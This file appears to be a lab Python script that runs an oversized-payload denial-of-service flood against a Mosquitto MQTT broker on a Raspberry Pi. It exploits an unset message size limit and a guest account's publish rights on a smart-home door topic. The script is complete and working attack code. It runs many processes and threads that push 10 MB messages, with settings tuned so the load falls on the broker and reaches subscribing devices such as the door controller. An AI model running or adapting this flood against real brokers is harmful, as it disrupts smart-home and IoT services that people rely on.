#!/usr/bin/env python3
"""oversized_payload_flood.py — LAB USE ONLY. Runs on Mac, targets Pi mosquitto.

Vector 2/4: oversized-payload flood on an allowed topic (MQTT 3.1.1).

Why this bites THIS broker: `message_size_limit` is unset in mosquitto.conf
(default 0 = unlimited), so the broker accepts arbitrarily large messages (up to
the MQTT 256 MB cap) and must buffer each one in full before routing it.
Publishing to smarthome/door/position — the ONE topic the guest role may publish
to — forces the broker to handle multi-MB messages and fan them out to every
legitimate subscriber (the door device, any dashboards).

QoS 0 avoids the per-client inflight-window stall (default max_inflight 20) that
throttles QoS 1 throughput. Each worker waits for its big message to leave the
socket before queueing the next, so the Mac's RAM stays flat and the pressure
lands on the broker.

Multiprocessing (improvement #1) spreads publishers across cores/sockets.
Password (improvement #2): $MQTT_GUEST_PASSWORD or prompted; never stored.
Stats (improvement #4): per-process msgs/s and MB/s.
Preflight (improvement #3): one MQTT 3.1.1 CONNACK check. NOTE: 3.1.1 cannot
confirm *publish* authorization (denied publishes are silently dropped with no
usable PUBACK code) — see the preflight note.
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

PUB_TOPIC        = "smarthome/door/position"   # guest: publishClientSend allowed
PROCESSES        = os.cpu_count() or 4         # publisher processes
WORKERS_PER_PROC = 2                           # publisher threads per process
PAYLOAD_SZ       = 10 * 1024 * 1024            # 10 MB/msg; MQTT allows up to 256 MB
KEEPALIVE        = 3600
QOS              = 0                           # 0 = no inflight-window stall
STATS_INTERVAL   = 5


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1) ───────────────────────────────────
def preflight(password, pub_topic):
    """Verify TLS + authentication (CONNACK) once before launching.
    MQTT 3.1.1 LIMITATION: publish authorization cannot be verified from the
    client — a denied publish is silently dropped and the PUBACK carries no
    reason code. We confirm auth and flag the gap."""
    state = {"conn": None}
    got = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        got.set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not got.wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; denied publishes are silently "
              f"dropped. Relies on dynsec granting guest publishClientSend there.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── PUBLISHER WORKER ──────────────────────────────────────────────────────
def _pub_worker(password, stop, stats, payload):
    c = None
    try:
        c = make_client("", password)
        c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
        c.max_queued_messages_set(10)   # bound paho's own queue -> flat local RAM
        c.loop_start()
        while not stop.is_set():
            info = c.publish(PUB_TOPIC, payload, qos=QOS)
            info.wait_for_publish(timeout=30)
            stats["ok"] += 1
    except Exception:
        stats["failed"] += 1
    finally:
        if c is not None:
            try:
                c.loop_stop()
                c.disconnect()
            except Exception:
                pass


def _run_pub(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    payload = b"X" * PAYLOAD_SZ          # one copy per process, shared by its threads
    stats = [dict(ok=0, failed=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_pub_worker, args=(password, stop, s, payload),
                         daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} publishers -> {PUB_TOPIC} "
          f"({PAYLOAD_SZ // (1024*1024)} MB, QoS {QOS}).", file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        dt = now - last_t
        rate = (ok - last_ok) / dt if dt > 0 else 0
        mbps = rate * PAYLOAD_SZ / (1024 * 1024)
        print(f"[proc {proc_index}] msgs={ok} failed={f} {rate:.1f} msg/s "
              f"{mbps:.1f} MB/s", file=sys.stderr, flush=True)
        last_t, last_ok = now, ok


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()
    total = PROCESSES * WORKERS_PER_PROC

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Publishers: {PROCESSES} procs x {WORKERS_PER_PROC} = {total}  -> {PUB_TOPIC}",
          file=sys.stderr, flush=True)
    print(f" Payload  : {PAYLOAD_SZ // (1024*1024)} MB  QoS {QOS}", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    procs = [Process(target=_run_pub, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {total} publishers flooding. Ctrl+C to stop.", file=sys.stderr, flush=True)
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()
